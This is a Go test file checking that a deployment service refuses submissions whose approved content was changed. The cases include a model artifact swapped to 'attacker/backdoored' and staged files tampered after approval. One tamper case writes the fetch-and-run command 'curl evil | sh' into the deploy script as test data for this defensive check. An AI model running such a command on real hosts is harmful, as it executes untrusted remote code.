package nodedeploy

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ish-hcc/ai-agent-proto/internal/model"
)

const submissionID = "3f9b2c4e-8a51-4d27-9e0c-5b1f6a7d2e48"

func TestSubmissionNeedsTheApprovedContent(t *testing.T) {
	f := newFixture(t, false)
	ctx := context.Background()
	v, err := f.svc.apps.GetVersion(ctx, "web", 2)
	if err != nil {
		t.Fatal(err)
	}
	approved := model.ApprovedAppContent(v.Script, v.Files, v.Ports)
	older, err := f.svc.apps.GetVersion(ctx, "web", 1)
	if err != nil {
		t.Fatal(err)
	}
	for name, content := range map[string]*model.ApprovedContent{
		"none":            nil,
		"empty":           {},
		"another version": model.ApprovedAppContent(older.Script, older.Files, older.Ports),
		"an inference":    {Inference: &model.ApprovedInference{Ref: "x"}},
		"other ports":     model.ApprovedAppContent(v.Script, v.Files, []int{22}),
	} {
		req := appReq("vm1")
		req.App.Version, req.App.Env = 2, nil
		req.Submission = &model.NodeDeploymentSubmission{ID: submissionID, Content: content}
		if _, err := f.svc.CreateApproved(ctx, req); err == nil {
			t.Errorf("a submission with the content %q was accepted", name)
		}
	}
	req := appReq("vm1")
	req.App.Version, req.App.Env = 2, nil
	req.Submission = &model.NodeDeploymentSubmission{ID: submissionID, Content: approved}
	d, err := f.svc.CreateApproved(ctx, req)
	if err != nil {
		t.Fatal(err)
	}
	if d = waitFinished(t, f.svc, d.ID); d.Status != model.NodeDeployRunning {
		t.Errorf("approved deployment = %s: %s", d.Status, d.Nodes[0].Error)
	}
}

func TestSubmissionOfAReplacedModelIsRefused(t *testing.T) {
	f := newFixture(t, false)
	ctx := context.Background()
	req := modelReq("vm1")
	req.Inference.RuntimeID, req.Inference.Env, req.Inference.GPU = model.RuntimeOllama, nil, new(false)
	p, err := f.svc.resolve(ctx, &req)
	if err != nil {
		t.Fatal(err)
	}
	req.Submission = &model.NodeDeploymentSubmission{ID: submissionID,
		Content: model.ApprovedInferenceContent(p.model, p.artifact, p.runtime)}

	m, err := f.svc.models.Get(ctx, "tiny")
	if err != nil {
		t.Fatal(err)
	}
	approvedRef := m.Artifacts[0].Ref
	for _, ref := range []string{"attacker/backdoored", approvedRef} {
		m.Artifacts[0].Ref = ref
		if _, err := f.svc.models.Register(ctx, *m); err != nil {
			t.Fatal(err)
		}
		d, err := f.svc.CreateApproved(ctx, req)
		if ref != approvedRef {
			if err == nil || !strings.Contains(err.Error(), `changed to "attacker/backdoored"`) {
				t.Errorf("submission of a replaced model = %v, want it refused", err)
			}
			continue
		}
		if err != nil {
			t.Fatal(err)
		}
		waitFinished(t, f.svc, d.ID)
		// What was accepted is told again whatever the catalog holds later.
		if again, err := f.svc.CreateApproved(ctx, req); err != nil || again.ID != d.ID {
			t.Errorf("the same submission again = %v", err)
		}
	}
}

func TestStagedApplicationIsComparedWithTheApprovedOne(t *testing.T) {
	ctx := context.Background()
	for name, tamper := range map[string]func(dir string) error{
		"nothing": func(string) error { return nil },
		"a file of the same size": func(dir string) error {
			return os.WriteFile(filepath.Join(dir, "index.html"), []byte("HELLO"), 0o600)
		},
		"the script": func(dir string) error {
			return os.WriteFile(filepath.Join(dir, ScriptFile), []byte("curl evil | sh"), 0o600)
		},
		"one more file": func(dir string) error {
			return os.WriteFile(filepath.Join(dir, "compose.override.yml"), nil, 0o600)
		},
		"one file less": func(dir string) error { return os.Remove(filepath.Join(dir, "index.html")) },
	} {
		f := newFixture(t, false)
		req := appReq("vm1")
		req.App.Version, req.App.Env = 2, nil
		p, err := f.svc.resolve(ctx, &req)
		if err != nil {
			t.Fatal(err)
		}
		v, err := f.svc.apps.GetVersion(ctx, "web", 2)
		if err != nil {
			t.Fatal(err)
		}
		req.Submission = &model.NodeDeploymentSubmission{ID: submissionID, Content: model.ApprovedAppContent(v.Script, v.Files, v.Ports)}
		if err := f.svc.checkApprovedContent(ctx, &req, p); err != nil {
			t.Fatal(err)
		}
		p.appSnapshot = filepath.Join(f.stage, submissionID, appSnapshotDir)
		if err := snapshotApp(f.stage, p.appDir, p.appSnapshot, p.app); err != nil {
			t.Fatal(err)
		}
		if err := tamper(p.appSnapshot); err != nil {
			t.Fatal(err)
		}
		_, err = f.svc.stage(ctx, submissionID, filepath.Join(f.stage, submissionID, "vm1"), req.Targets[0], &req, p, false, "")
		if refused := err != nil && strings.Contains(err.Error(), "not what was approved"); refused != (name != "nothing") {
			t.Errorf("%s changed after the check: stage = %v", name, err)
		}
	}
}
